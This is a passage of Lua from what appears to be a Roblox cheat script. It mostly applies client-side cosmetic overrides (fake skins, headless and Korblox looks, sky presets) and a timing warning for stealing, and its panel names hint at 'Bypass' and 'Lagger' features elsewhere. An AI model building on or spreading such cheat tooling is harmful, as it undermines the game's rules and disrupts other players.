					c:SetAttribute("_ExoticOrigHad" .. itemName, nil)
				end
			end
			local head = c:FindFirstChild("Head")
			if head then
				local orig = head:GetAttribute("_ExoticFaceOrig")
				if orig ~= nil then
					local face = head:FindFirstChild("face") or head:FindFirstChildWhichIsA("Decal")
					if face then pcall(function() face.Texture = orig end) end
					head:SetAttribute("_ExoticFaceOrig", nil)
				end
			end
		end
		local function applyFace(c)
			local head = c:FindFirstChild("Head")
			local newDecal = findFirst(loadAsset(EXOTIC_FACE_ID), "Decal")
			if not head or not newDecal then return end
			local face = head:FindFirstChild("face") or head:FindFirstChildWhichIsA("Decal")
			if face then
				if head:GetAttribute("_ExoticFaceOrig") == nil then head:SetAttribute("_ExoticFaceOrig", face.Texture) end
				face.Texture = newDecal.Texture
			else
				local d = mark(newDecal:Clone())
				d.Name = "face"
				d.Face = Enum.NormalId.Front
				d.Parent = head
			end
		end
		local function applyClothes(c)
			for _, spec in ipairs({
				{className = "Pants", assetId = EXOTIC_PANTS_ID},
				{className = "Shirt", assetId = EXOTIC_SHIRT_ID},
			}) do
				local clothing = c:FindFirstChildOfClass(spec.className)
				local hadItem = clothing ~= nil
				c:SetAttribute("_ExoticOrigHad" .. spec.className, hadItem)
				if clothing then
					c:SetAttribute("_ExoticOrig" .. spec.className .. "Template", clothing.Template)
				else
					clothing = Instance.new(spec.className)
					clothing.Name = spec.className
					clothing.Parent = c
					mark(clothing)
				end
				clothing.Template = "rbxassetid://" .. tostring(spec.assetId)
			end
		end
		local function applyHat(c, hum)
			local src = findFirst(loadAsset(EXOTIC_HAT_ID), "Accessory")
			if not src then return end
			local a = mark(src:Clone())
			pcall(function() hum:AddAccessory(a) end)
			if a.Parent ~= c then a.Parent = c end
			local handle = a:FindFirstChild("Handle")
			if not handle or not handle:IsA("BasePart") then return end
			if handle:FindFirstChildWhichIsA("Weld") then return end
			local ha = handle:FindFirstChildWhichIsA("Attachment")
			if not ha then return end
			for _, o in ipairs(c:GetDescendants()) do
				if o:IsA("Attachment") and o.Name == ha.Name and not o:IsDescendantOf(a) and o.Parent:IsA("BasePart") then
					handle.Anchored = false; handle.CanCollide = false; handle.Massless = true
					handle.CFrame = o.Parent.CFrame * o.CFrame * ha.CFrame:Inverse()
					local w = Instance.new("WeldConstraint")
					w.Part0 = o.Parent; w.Part1 = handle; w.Parent = handle
					break
				end
			end
		end
		local function applyChar(c)
			if not c then return end
			local hum = c:WaitForChild("Humanoid", 5)
			local head = c:WaitForChild("Head", 5)
			if not hum or not head or not enabled or not c.Parent then return end
			restoreChar(c)
			pcall(applyClothes, c)
			pcall(applyFace, c)
			pcall(applyHat, c, hum)
		end
		local function applyAll()
			for _, plr in ipairs(Players:GetPlayers()) do
				if plr.Character then task.spawn(applyChar, plr.Character) end
			end
		end
		local function restoreAll()
			for _, plr in ipairs(Players:GetPlayers()) do restoreChar(plr.Character) end
		end
		local function watchPlayer(plr)
			_G.__ExoticTrackConn(plr.CharacterAdded:Connect(function(c)
				if not enabled then return end
				task.wait(1)
				if enabled then task.spawn(applyChar, c) end
			end))
		end
		for _, plr in ipairs(Players:GetPlayers()) do watchPlayer(plr) end
		_G.__ExoticTrackConn(Players.PlayerAdded:Connect(watchPlayer))
		FeaturePostToggle["Awoken Skin"] = function(on)
			enabled = on == true
			if enabled then task.spawn(applyAll) else restoreAll() end
		end
		_G.__ExoticTrackStopper(function() enabled = false; restoreAll() end)
		toggleStates["Awoken Skin"] = false
		if false then
			enabled = true
			task.defer(applyAll)
		end
	end
	do
		local BAT_SKIN_ASSET_ID = "rbxassetid://18566246244"
		local BAT_SKIN_COLORS = {
			["Abyss Blue"] = Color3.fromRGB(0, 40, 150),
			["Venom Green"] = Color3.fromRGB(20, 255, 50),
			["Royal Gold"] = Color3.fromRGB(255, 200, 0),
			["Velvet Rose"] = Color3.fromRGB(220, 20, 100),
			["Crimson Night"] = Color3.fromRGB(90, 0, 20),
		}
		local batSkinModes = { "Default", "Abyss Blue", "Venom Green", "Royal Gold", "Velvet Rose", "Crimson Night", "RGB" }
		batSkinMode = batSkinMode or "Default"
		local cachedBatVisual = nil
		local batVisualLoading = false
		local originalBatHandles = setmetatable({}, { __mode = "k" })
		local batSkinGeneration = 0
		local function getBatVisual()
			if cachedBatVisual then return cachedBatVisual end
			if batVisualLoading then return nil end
			batVisualLoading = true
			local ok, objects = pcall(function() return game:GetObjects(BAT_SKIN_ASSET_ID) end)
			if ok and type(objects) == "table" and #objects > 0 then
				local root = objects[1]
				cachedBatVisual = root:IsA("BasePart") and root or root:FindFirstChildWhichIsA("BasePart", true)
			end
			batVisualLoading = false
			return cachedBatVisual
		end
		local function tintBatVisual(visual, color)
			if not visual then return end
			visual.Color = color
			if visual:IsA("UnionOperation") then pcall(function() visual.UsePartColor = true end) end
			local mesh = visual:FindFirstChildWhichIsA("SpecialMesh")
			if mesh then mesh.VertexColor = Vector3.new(color.R, color.G, color.B) end
		end
		local function restoreBat(tool)
			if not tool then return end
			local handle = tool:FindFirstChild("Handle")
			local saved = handle and originalBatHandles[handle]
			local visual = tool:FindFirstChild("CustomUnionVisual")
			if visual then pcall(function() visual:Destroy() end) end
			if not handle or not saved then return end
			handle.Transparency = saved.transparency
			for object, transparency in pairs(saved.children) do
				if object and object.Parent then pcall(function() object.Transparency = transparency end) end
			end
		originalBatHandles[handle] = nil
		end
		local function applyBatSkin(tool, token)
			if not tool or tool.Name ~= "Bat" then return end
			local handle = tool:FindFirstChild("Handle") or tool:WaitForChild("Handle", 2)
			if not handle or not handle:IsA("BasePart") then return end
			if batSkinMode == "Default" then restoreBat(tool); return end
			if token and token ~= batSkinGeneration then return end
			if not originalBatHandles[handle] then
				local children = {}
				for _, child in ipairs(handle:GetChildren()) do
					if child:IsA("SpecialMesh") or child:IsA("Mesh") or child:IsA("Decal") then children[child] = child.Transparency end
				end
				originalBatHandles[handle] = { transparency = handle.Transparency, children = children }
			end
			local source = getBatVisual()
			if not source then
				task.delay(0.25, function() if tool.Parent and batSkinMode ~= "Default" then applyBatSkin(tool, token) end end)
				return
			end
			local old = tool:FindFirstChild("CustomUnionVisual")
			if old then old:Destroy() end
			handle.Transparency = 1
			for child in pairs(originalBatHandles[handle].children) do pcall(function() child.Transparency = 1 end) end
			local visual = source:Clone()
			visual.Name = "CustomUnionVisual"
			visual.CanCollide = false; visual.CanTouch = false; visual.CanQuery = false; visual.Massless = true; visual.Anchored = false
			local tempModel = Instance.new("Model")
			visual.Parent = tempModel; tempModel.PrimaryPart = visual; tempModel:ScaleTo(2); visual.Parent = nil; tempModel:Destroy()
			if batSkinMode == "RGB" then tintBatVisual(visual, Color3.fromHSV((tick() % 3) / 3, 1, 1)) elseif BAT_SKIN_COLORS[batSkinMode] then tintBatVisual(visual, BAT_SKIN_COLORS[batSkinMode]) end
			for _, child in ipairs(visual:GetChildren()) do if child:IsA("Weld") or child:IsA("WeldConstraint") then child:Destroy() end end
			visual.CFrame = handle.CFrame * CFrame.new(-0.02, -0.52, -0.2) * CFrame.Angles(math.rad(45), 0, math.rad(5))
			visual.Parent = tool
			local weld = Instance.new("WeldConstraint"); weld.Part0 = handle; weld.Part1 = visual; weld.Parent = visual
		end
		local function scanBatContainer(container)
			for _, child in ipairs(container:GetChildren()) do if child:IsA("Tool") and child.Name == "Bat" then task.spawn(applyBatSkin, child, batSkinGeneration) end end
		end
		local function hookBatContainer(container)
			if not container then return end
			scanBatContainer(container)
			_G.__ExoticTrackConn(container.ChildAdded:Connect(function(child) if child:IsA("Tool") and child.Name == "Bat" then task.defer(applyBatSkin, child, batSkinGeneration) end end))
		end
		local function clearAllBats()
			for _, container in ipairs({ Player.Character, Player:FindFirstChild("Backpack") }) do if container then for _, child in ipairs(container:GetChildren()) do if child:IsA("Tool") and child.Name == "Bat" then restoreBat(child) end end end end
		end
		local function setBatSkin(mode)
			mode = tostring(mode)
			for _, candidate in ipairs(batSkinModes) do if candidate == mode then batSkinMode = mode; break end end
			batSkinGeneration = batSkinGeneration + 1
			if batSkinMode == "Default" then clearAllBats() else
				for _, container in ipairs({ Player.Character, Player:FindFirstChild("Backpack") }) do if container then scanBatContainer(container) end end
			end
			saveConfig()
			return batSkinMode
		end
		_G.__ExoticBatSkinSet = setBatSkin
		_G.__ExoticBatSkinModes = batSkinModes
		_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(character)
			task.wait(0.5); hookBatContainer(character); hookBatContainer(Player:FindFirstChild("Backpack"))
		end))
		hookBatContainer(Player.Character)
		hookBatContainer(Player:FindFirstChild("Backpack"))
		local _rgbBatAcc = 0
		_G.__ExoticTrackConn(RunService.RenderStepped:Connect(function(dt)
			if batSkinMode ~= "RGB" then return end
			_rgbBatAcc = _rgbBatAcc + (dt or 0)
			if _rgbBatAcc < 0.033 then return end
			_rgbBatAcc = 0
			local character = Player.Character; local tool = character and character:FindFirstChild("Bat"); local visual = tool and tool:FindFirstChild("CustomUnionVisual")
			if visual then tintBatVisual(visual, Color3.fromHSV((tick() % 3) / 3, 1, 1)) end
		end))
		_G.__ExoticTrackStopper(function() batSkinGeneration = batSkinGeneration + 1; clearAllBats(); cachedBatVisual = nil end)
		if batSkinMode ~= "Default" then task.defer(function() setBatSkin(batSkinMode) end) end
	end
	_G._ExoticCustomSkinPicked = function(name)
		name = tostring(name)
		if _G.__ExoticVioletteSkinSet then pcall(_G.__ExoticVioletteSkinSet, name) end
		if not toggleStates["Awoken Custom Skins"] then setFeature("Awoken Custom Skins", true) end
	end
	do
	local appearanceState = _G.__ExoticVisualAppearanceState
	if type(appearanceState) ~= "table" or appearanceState.version ~= 2 then
		appearanceState = {
			version = 2,
			headless = setmetatable({}, {__mode = "k"}),
			korblox = setmetatable({}, {__mode = "k"}),
		}
		_G.__ExoticVisualAppearanceState = appearanceState
	end
	appearanceState.setHeadless = function(active, character)
		character = character or Player.Character
		local head = character and character:FindFirstChild("Head")
		if not head or not head:IsA("BasePart") then return false end
		if active then
			if not appearanceState.headless[character] then
				local saved = {headTransparency = head.Transparency, headLocalTransparency = head.LocalTransparencyModifier, faces = {}}
				for _, item in ipairs(head:GetChildren()) do
					if item:IsA("Decal") or item:IsA("Texture") then
						table.insert(saved.faces, {item = item, transparency = item.Transparency})
					end
				end
				appearanceState.headless[character] = saved
			end
			head.Transparency = 1
			head.LocalTransparencyModifier = 1
			for _, item in ipairs(head:GetChildren()) do
				if item:IsA("Decal") or item:IsA("Texture") then item.Transparency = 1 end
			end
			return true
		end
		local saved = appearanceState.headless[character]
		if not saved then return false end
		head.Transparency = saved.headTransparency
		head.LocalTransparencyModifier = saved.headLocalTransparency
		for _, face in ipairs(saved.faces) do
			if face.item and face.item.Parent then face.item.Transparency = face.transparency end
		end
		return true
	end
	appearanceState.setKorblox = function(active, character)
		character = character or Player.Character
		if not character then return false end
		local saved = appearanceState.korblox[character]
		if not active then
			local oldVisual = character:FindFirstChild("ExoticVisual_Korblox")
			if oldVisual then pcall(function() oldVisual:Destroy() end) end
			for _, child in ipairs(character:GetChildren()) do
				if child:IsA("CharacterMesh") and child.Name == "ExoticVisual_KorbloxCharacterMesh" then
					pcall(function() child:Destroy() end)
				end
			end
			if not saved then return false end
			for _, partState in ipairs(saved.parts) do
				if partState.part and partState.part.Parent then
					partState.part.Transparency = partState.transparency
					partState.part.LocalTransparencyModifier = partState.localTransparency
				end
			end
			return true
		end
		local target = character:FindFirstChild("LeftUpperLeg") or character:FindFirstChild("Left Leg")
		if not target or not target:IsA("BasePart") then return false end
		local ok, objects = pcall(function() return game:GetObjects("rbxassetid://139607673") end)
		if not ok or not objects or not objects[1] then
			warn("Vest Korblox: no se pudo cargar el asset 139607673")
			return false
		end
		local oldVisual = character:FindFirstChild("ExoticVisual_Korblox")
		if oldVisual then pcall(function() oldVisual:Destroy() end) end
		for _, child in ipairs(character:GetChildren()) do
			if child:IsA("CharacterMesh") and child.Name == "ExoticVisual_KorbloxCharacterMesh" then
				pcall(function() child:Destroy() end)
			end
		end
		local visual = Instance.new("Model")
		visual.Name = "ExoticVisual_Korblox"
		for _, object in ipairs(objects) do object.Parent = visual end
		local importedParts = {}
		for _, descendant in ipairs(visual:GetDescendants()) do
			if descendant:IsA("BasePart") then table.insert(importedParts, descendant) end
		end
		local characterMeshes = {}
		for _, descendant in ipairs(visual:GetDescendants()) do
			if descendant:IsA("CharacterMesh") then table.insert(characterMeshes, descendant) end
		end
		if #importedParts == 0 and #characterMeshes == 0 then
			visual:Destroy()
			warn("Vest Korblox: el asset 139607673 no contiene piezas compatibles")
			return false
		end
		if not saved then
			saved = {parts = {}}
			for _, partName in ipairs({"LeftUpperLeg", "LeftLowerLeg", "LeftFoot", "Left Leg"}) do
				local part = character:FindFirstChild(partName)
				if part and part:IsA("BasePart") then
					table.insert(saved.parts, {part = part, transparency = part.Transparency, localTransparency = part.LocalTransparencyModifier})
				end
			end
			appearanceState.korblox[character] = saved
		end
		visual.Parent = character
		local isR15 = character:FindFirstChild("LeftUpperLeg") ~= nil
		if isR15 then
			for _, partState in ipairs(saved.parts) do
				if partState.part and partState.part.Parent then
					partState.part.Transparency = 1
					partState.part.LocalTransparencyModifier = 1
				end
			end
		end
		for _, part in ipairs(importedParts) do
			local matchingTarget = character:FindFirstChild(part.Name)
			if not matchingTarget or not matchingTarget:IsA("BasePart") then matchingTarget = target end
			part.Anchored = false
			part.CanCollide = false
			part.Massless = true
			part.CFrame = matchingTarget.CFrame
			local weld = Instance.new("WeldConstraint")
			weld.Part0 = matchingTarget
			weld.Part1 = part
			weld.Parent = part
		end
		for _, mesh in ipairs(characterMeshes) do
			mesh.Name = "ExoticVisual_KorbloxCharacterMesh"
			mesh.Parent = character
		end
		return true
	end
	FeaturePostToggle["Headless Visual"] = function(active)
		appearanceState.setHeadless(active == true, Player.Character)
	end
	FeaturePostToggle["Korblox Visual"] = function(active)
		task.spawn(appearanceState.setKorblox, active == true, Player.Character)
	end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(character)
		task.wait(0.75)
		if toggleStates["Headless Visual"] then appearanceState.setHeadless(true, character) end
		if toggleStates["Korblox Visual"] then appearanceState.setKorblox(true, character) end
	end))
	if toggleStates["Headless Visual"] then task.delay(0.5, appearanceState.setHeadless, true, Player.Character) end
	if toggleStates["Korblox Visual"] then task.delay(0.5, appearanceState.setKorblox, true, Player.Character) end
	end
	do
	local skyOrigLighting = {
	Ambient = Lighting.Ambient,
	Brightness = Lighting.Brightness,
	ClockTime = Lighting.ClockTime,
	FogColor = Lighting.FogColor,
	FogEnd = Lighting.FogEnd,
	GlobalShadows = Lighting.GlobalShadows,
	EnvironmentDiffuseScale = Lighting.EnvironmentDiffuseScale,
	EnvironmentSpecularScale = Lighting.EnvironmentSpecularScale,
	OutdoorAmbient = Lighting.OutdoorAmbient,
	}
	local skyActiveColorCorr = nil
	skyCurrentMode = _G.__ExoticSkyChangerMode or "night"
	do
		local okModes = { night=true, aurora=true, sunset=true, galaxy=true, cyber=true, sakura=true, bloodmoon=true, volcanic=true, vaporwave=true, toxic=true,
			blue=true, cherry=true, ocean=true, dusk=true, purple=true }
		if not okModes[tostring(skyCurrentMode)] then skyCurrentMode = "night"; _G.__ExoticSkyChangerMode = "night" end
	end
	local skyActiveAtmos = nil
	_G.__SkyPresetOrder = { "night", "aurora", "sunset", "galaxy", "cyber", "sakura", "bloodmoon", "volcanic", "vaporwave", "toxic" }
	local function clearSkyColorCorr()
	if skyActiveAtmos then
	pcall(function() skyActiveAtmos:Destroy() end)
	skyActiveAtmos = nil
	end
	if skyActiveColorCorr then
	pcall(function() skyActiveColorCorr:Destroy() end)
	skyActiveColorCorr = nil
	end
	end
	local function restoreSkyLighting()
	clearSkyColorCorr()
	pcall(function()
	Lighting.Ambient = skyOrigLighting.Ambient
	Lighting.Brightness = skyOrigLighting.Brightness
	Lighting.ClockTime = skyOrigLighting.ClockTime
	Lighting.FogColor = skyOrigLighting.FogColor
	Lighting.FogEnd = skyOrigLighting.FogEnd
	Lighting.GlobalShadows = skyOrigLighting.GlobalShadows
	Lighting.EnvironmentDiffuseScale = skyOrigLighting.EnvironmentDiffuseScale
	Lighting.EnvironmentSpecularScale = skyOrigLighting.EnvironmentSpecularScale
	Lighting.OutdoorAmbient = skyOrigLighting.OutdoorAmbient
	end)
	end
	function applySky(kind)
	if kind == nil or kind == "none" then
	restoreSkyLighting()
	return
	end
	clearSkyColorCorr()
	local cc = Instance.new("ColorCorrectionEffect")
	cc.Parent = Lighting
	skyActiveColorCorr = cc
	local P = {
	night      = { clock = 22,   bright = 2,   amb = {110,100,130}, out = {120,110,140}, fog = {80,50,120},   tint = {180,160,220}, sat = 0.35, con = 0.08, atm = {{120,60,180},{60,20,100},0.35,0.5} },
	aurora     = { clock = 14,   bright = 3,   amb = {150,120,150}, out = {160,130,150}, fog = {200,100,180},  tint = {255,160,230}, sat = 0.5,  con = 0.1,  atm = {{255,80,200},{255,20,150},0.4,0.6} },
	sunset     = { clock = 17.2, bright = 2.5, amb = {170,120,100}, out = {180,130,110}, fog = {255,140,90},   tint = {255,190,150}, sat = 0.45, con = 0.1,  atm = {{255,130,60},{255,80,30},0.4,0.55} },
	galaxy     = { clock = 0,    bright = 1.5, amb = {70,60,100},   out = {80,70,110},   fog = {35,15,70},     tint = {200,160,255}, sat = 0.5,  con = 0.12, atm = {{40,20,80},{20,10,50},0.2,0.25} },
	cyber      = { clock = 21,   bright = 2.2, amb = {90,130,170},  out = {100,140,180}, fog = {40,120,180},   tint = {120,220,255}, sat = 0.45, con = 0.1,  atm = {{0,200,255},{150,0,255},0.35,0.5} },
	sakura     = { clock = 11,   bright = 3.2, amb = {170,150,160}, out = {180,160,170}, fog = {255,210,230},  tint = {255,210,230}, sat = 0.35, con = 0.05, atm = {{255,200,220},{255,170,200},0.28,0.4} },
	bloodmoon  = { clock = 22.5, bright = 1.8, amb = {130,70,70},   out = {150,80,80},   fog = {120,40,40},    tint = {255,150,150}, sat = 0.4,  con = 0.1,  atm = {{220,80,80},{120,40,40},0.4,0.45} },
	volcanic   = { clock = 19,   bright = 2.2, amb = {180,110,80},  out = {200,120,90},  fog = {200,90,50},    tint = {255,180,120}, sat = 0.4,  con = 0.1,  atm = {{255,110,60},{180,70,40},0.45,0.55} },
	vaporwave  = { clock = 19.5, bright = 2.4, amb = {180,120,200}, out = {190,130,210}, fog = {180,80,220},   tint = {255,150,230}, sat = 0.5,  con = 0.1,  atm = {{255,100,220},{120,60,255},0.4,0.55} },
	toxic      = { clock = 13,   bright = 2.5, amb = {140,180,80},  out = {150,190,90},  fog = {80,160,40},    tint = {190,255,150}, sat = 0.5,  con = 0.1,  atm = {{100,220,40},{60,150,20},0.4,0.45} },
	blue = nil, cherry = nil, ocean = nil, dusk = nil, purple = nil,
	}
	P.blue = P.cyber
	P.cherry = P.sakura
	P.ocean = P.cyber
	P.dusk = P.vaporwave
	P.purple = P.vaporwave
	local pr = P[kind] or P.blue
	local function c3(t) return Color3.fromRGB(t[1], t[2], t[3]) end
	local function lift(color, amount) return color:Lerp(Color3.new(1, 1, 1), amount) end
	local isNight = pr.clock < 6 or pr.clock >= 18
	Lighting.ClockTime = pr.clock
	Lighting.Brightness = math.max(pr.bright, 2)
	Lighting.Ambient = lift(c3(pr.amb), isNight and 0.45 or 0.3)
	Lighting.OutdoorAmbient = lift(c3(pr.out), isNight and 0.4 or 0.25)
	Lighting.FogColor = lift(c3(pr.fog), 0.25)
	cc.TintColor = lift(c3(pr.tint), 0.5)
	cc.Saturation = pr.sat
	cc.Contrast = math.min(pr.con, 0.05)
	cc.Brightness = isNight and 0.06 or 0
	pcall(function()
	local at = Instance.new("Atmosphere")
	at.Color = c3(pr.atm[1])
	at.Decay = lift(c3(pr.atm[2]), 0.3)
	at.Density = pr.atm[3]
	at.Haze = pr.atm[4]
	at.Parent = Lighting
	skyActiveAtmos = at
	end)
	end
	FeaturePostToggle["Sky Changer"] = function(active)
	if active then
	if toggleStates["Purple Sky"] then
	toggleStates["Purple Sky"] = false
	if toggleVisualUpdaters["Purple Sky"] then pcall(toggleVisualUpdaters["Purple Sky"]) end
	end
	applySky(skyCurrentMode)
	else
	restoreSkyLighting()
	end
	end
	FeaturePostToggle["Purple Sky"] = function(active)
	toggleStates["Purple Sky"] = false
	end
	local skyChangerToggle = makeToggleNoKeybind(visualSection, "Sky Changer", "Sky Changer")
	if skyChangerToggle then
	local skyModeBtn = Instance.new("TextButton", skyChangerToggle)
	skyModeBtn.Name = "SkyModeBtn"
	skyModeBtn.Size = UDim2.new(0, 66, 0, 20)
	skyModeBtn.Position = UDim2.new(1, -74, 0.5, -10)
	skyModeBtn.AnchorPoint = Vector2.new(0, 0)
	skyModeBtn.BackgroundColor3 = Color3.fromRGB(30,30,38)
	skyModeBtn.BorderSizePixel = 0
	skyModeBtn.Text = "BLUE"
	skyModeBtn.TextColor3 = Color3.fromRGB(225,238,255)
	skyModeBtn.Font = Enum.Font.FredokaOne
	skyModeBtn.TextSize = isMobile and 8 or 9
	skyModeBtn.AutoButtonColor = false
	skyModeBtn.ZIndex = 30
	Instance.new("UICorner", skyModeBtn).CornerRadius = UDim.new(0, 4)
	local skyModeStroke = Instance.new("UIStroke", skyModeBtn)
	skyModeStroke.Color = Color3.fromRGB(255,255,255)
	skyModeStroke.Thickness = 1
	skyModeStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	local function updateSkyModeBtn()
	local short = {
		night="NIGHT", aurora="AURORA", sunset="SUNSET", galaxy="GALAXY", cyber="CYBER",
		sakura="SAKURA", bloodmoon="BLOOD", volcanic="VOLCANO", vaporwave="VAPOR", toxic="TOXIC",
		blue="BLUE", cherry="CHERRY", ocean="OCEAN", dusk="DUSK", purple="PURPLE",
	}
	local label = short[tostring(skyCurrentMode)] or string.upper(tostring(skyCurrentMode or "night"))
	skyModeBtn.Text = label
	skyModeBtn.BackgroundColor3 = Color3.fromRGB(30,30,38)
	skyModeBtn.TextColor3 = Color3.fromRGB(225,238,255)
	skyModeStroke.Color = Color3.fromRGB(255,255,255)
	skyModeStroke.Thickness = 1
	skyModeBtn.TextStrokeTransparency = 1
	end
	updateSkyModeBtn()
	connectBtn(skyModeBtn, function()
	local order = _G.__SkyPresetOrder
	local idx = 0
	for i, m in ipairs(order) do if m == skyCurrentMode then idx = i break end end
	skyCurrentMode = order[(idx % #order) + 1]
	_G.__ExoticSkyChangerMode = skyCurrentMode
	saveConfig()
	updateSkyModeBtn()
	if toggleStates["Sky Changer"] then
	applySky(skyCurrentMode)
	end
	end)
	end
	if toggleStates["Sky Changer"] then
	task.delay(0.2, function() applySky(skyCurrentMode) end)
	end
	end
	do
		local e01Gui, e01StartedAt = nil, nil
		local function e01Accent()
			if type(_G.__ExoticAccentColor) == "function" then
				local ok, c = pcall(_G.__ExoticAccentColor)
				if ok and typeof(c) == "Color3" then return c end
		end
			return Color3.fromRGB(139, 92, 246)
		end
		local function e01IsCarrying()
			local char = Player.Character
			if not char then return false end
			local stealing = false
			pcall(function() stealing = Player:GetAttribute("Stealing") == true end)
			if stealing then return true end
			if char:GetAttribute("Stealing") == true then return true end
			for _, child in ipairs(char:GetChildren()) do
				local n = string.lower(child.Name)
				if n:find("brain", 1, true) or n:find("animal", 1, true) or n:find("carry", 1, true) or n:find("steal", 1, true) then
					return true
				end
			end
			local hum = char:FindFirstChildOfClass("Humanoid")
			if hum and hum.WalkSpeed > 0 and hum.WalkSpeed <= 25 and hum.WalkSpeed ~= 16 then
				return true
			end
			return false
		end
		local function ensureE01Gui()
			if e01Gui and e01Gui.Parent then return e01Gui end
			local gui = Instance.new("ScreenGui")
			gui.Name = "ExoticE01Warning"
			gui.ResetOnSpawn = false
			gui.IgnoreGuiInset = true
			gui.DisplayOrder = 80
			pcall(function()
				gui.Parent = Player:WaitForChild("PlayerGui")
			end)
			if not gui.Parent then gui.Parent = Player:WaitForChild("PlayerGui") end
			local bar = Instance.new("Frame")
			bar.Name = "Bar"
			bar.AnchorPoint = Vector2.new(0.5, 0)
			bar.Position = UDim2.new(0.5, 0, 0, 18)
			bar.Size = UDim2.new(0, 300, 0, 36)
			bar.BackgroundColor3 = Color3.fromRGB(8, 8, 12)
			bar.BackgroundTransparency = 0.2
			bar.BorderSizePixel = 0
			bar.ClipsDescendants = true
			bar.Parent = gui
			Instance.new("UICorner", bar).CornerRadius = UDim.new(1, 0)
			local stroke = Instance.new("UIStroke", bar)
			stroke.Name = "ThemeStroke"
			stroke.Thickness = 1.4
			stroke.Transparency = 0.25
			stroke.Color = e01Accent()
			local track = Instance.new("Frame", bar)
			track.Name = "Track"
			track.Position = UDim2.new(0, 3, 0, 3)
			track.Size = UDim2.new(1, -6, 1, -6)
			track.BackgroundColor3 = Color3.fromRGB(16, 14, 24)
			track.BackgroundTransparency = 0.35
			track.BorderSizePixel = 0
			track.ClipsDescendants = true
			Instance.new("UICorner", track).CornerRadius = UDim.new(1, 0)
			local fill = Instance.new("Frame", track)
			fill.Name = "Fill"
			fill.Size = UDim2.new(0, 0, 1, 0)
			fill.BackgroundColor3 = e01Accent()
			fill.BackgroundTransparency = 0.25
			fill.BorderSizePixel = 0
			Instance.new("UICorner", fill).CornerRadius = UDim.new(1, 0)
			local label = Instance.new("TextLabel", bar)
			label.Name = "Label"
			label.Size = UDim2.new(1, -16, 1, 0)
			label.Position = UDim2.new(0, 8, 0, 0)
			label.BackgroundTransparency = 1
			label.Font = Enum.Font.FredokaOne
			label.TextSize = 14
			label.Text = "DONT STEAL"
			label.TextColor3 = Color3.fromRGB(255, 255, 255)
			label.TextStrokeTransparency = 0.4
			label.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
			label.ZIndex = 2
			e01Gui = gui
			return gui
		end
		local e01Conn = nil
		local function stopE01()
			if e01Conn then pcall(function() e01Conn:Disconnect() end) e01Conn = nil end
			if e01Gui then e01Gui.Enabled = false end
			e01StartedAt = nil
		end
		local function startE01()
			if e01Conn then return end
			e01Conn = RunService.Heartbeat:Connect(function()
				if toggleStates["E01 Warning"] ~= true or not e01IsCarrying() then
					if e01Gui then e01Gui.Enabled = false end
					e01StartedAt = nil
					return
				end
				e01StartedAt = e01StartedAt or tick()
				local progress = math.clamp((tick() - e01StartedAt) / 2.6, 0, 1)
				local gui = ensureE01Gui()
				gui.Enabled = true
				local accent = e01Accent()
				local bar = gui:FindFirstChild("Bar")
				if bar then
					local stroke = bar:FindFirstChild("ThemeStroke")
					if stroke then stroke.Color = accent end
					local track = bar:FindFirstChild("Track")
					local fill = track and track:FindFirstChild("Fill")
					if fill then
						fill.Size = UDim2.new(progress, 0, 1, 0)
						fill.BackgroundColor3 = accent
					end
					local label = bar:FindFirstChild("Label")
					if label then
						local done = progress >= 1
						label.Text = done and "STEAL" or "DONT STEAL"
						label.TextColor3 = done and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(230, 225, 245)
					end
				end
			end)
			if _G.__ExoticTrackConn then _G.__ExoticTrackConn(e01Conn) end
		end
		_G.__ExoticTrackStopper(stopE01)
		FeaturePostToggle["E01 Warning"] = function(active)
			if active then startE01() else stopE01() end
		end
		if toggleStates["E01 Warning"] then task.defer(startE01) end
	end
	makeToggleNoKeybind(visualSection, "E01 Warning", "E01 Warning")
	makeToggleNoKeybind(visualSection, "Show Buttons", "Show Buttons")
	do
		_G.__ExoticPanelScales = type(_G.__ExoticPanelScales) == "table" and _G.__ExoticPanelScales or { Bypass = 1, Lagger = 1, AntiLose = 1 }
		local function cycleScale(key, btn)
			local ps = _G.__ExoticPanelScales
			local cur = math.clamp(tonumber(ps[key]) or 1, 0.6, 1.8)
			cur = cur + 0.1
			if cur > 1.8 then cur = 0.6 end
			ps[key] = math.floor(cur * 10 + 0.5) / 10
			if btn then btn.Text = string.format("%s  %.1fx", key:upper(), ps[key]) end
			pcall(saveConfig)
		end
		local function makeScaleBtn(label, key)
			local row = Instance.new("Frame", visualSection)
			row.Size = UDim2.new(1, 0, 0, 32)
			row.BackgroundColor3 = Color3.fromRGB(20, 18, 28)
			row.BackgroundTransparency = 0.25
			row.BorderSizePixel = 0
			Instance.new("UICorner", row).CornerRadius = UDim.new(0, 8)
			local name = Instance.new("TextLabel", row)
			name.Size = UDim2.new(0.55, 0, 1, 0)
			name.Position = UDim2.new(0, 8, 0, 0)
			name.BackgroundTransparency = 1
			name.Font = Enum.Font.FredokaOne
			name.TextSize = 11
			name.TextXAlignment = Enum.TextXAlignment.Left
			name.TextColor3 = Color3.fromRGB(230, 225, 245)
			name.Text = label
			local btn = Instance.new("TextButton", row)
			btn.Size = UDim2.new(0.4, -10, 0, 24)
			btn.Position = UDim2.new(0.58, 0, 0.5, -12)
			btn.BackgroundColor3 = Color3.fromRGB(40, 30, 60)
			btn.BorderSizePixel = 0
			btn.AutoButtonColor = false
			btn.Font = Enum.Font.FredokaOne
			btn.TextSize = 11
			btn.TextColor3 = Color3.fromRGB(200, 160, 255)
			local sc = math.clamp(tonumber(_G.__ExoticPanelScales[key]) or 1, 0.6, 1.8)
			btn.Text = string.format("%.1fx", sc)
			Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 6)
			btn.MouseButton1Click:Connect(function()
				cycleScale(key, btn)
				btn.Text = string.format("%.1fx", _G.__ExoticPanelScales[key])
			end)
		end
		makeToggleNoKeybind(visualSection, "Lock Panel Positions", "Lock Panel Positions")
		FeaturePostToggle["Lock Panel Positions"] = function(on)
			_G.__ExoticPanelsLocked = on == true
			pcall(saveConfig)
		end
		_G.__ExoticPanelsLocked = toggleStates["Lock Panel Positions"] == true or _G.__ExoticPanelsLocked == true
		toggleStates["Lock Panel Positions"] = _G.__ExoticPanelsLocked
	end
	do
		local BTN_LABELS = {
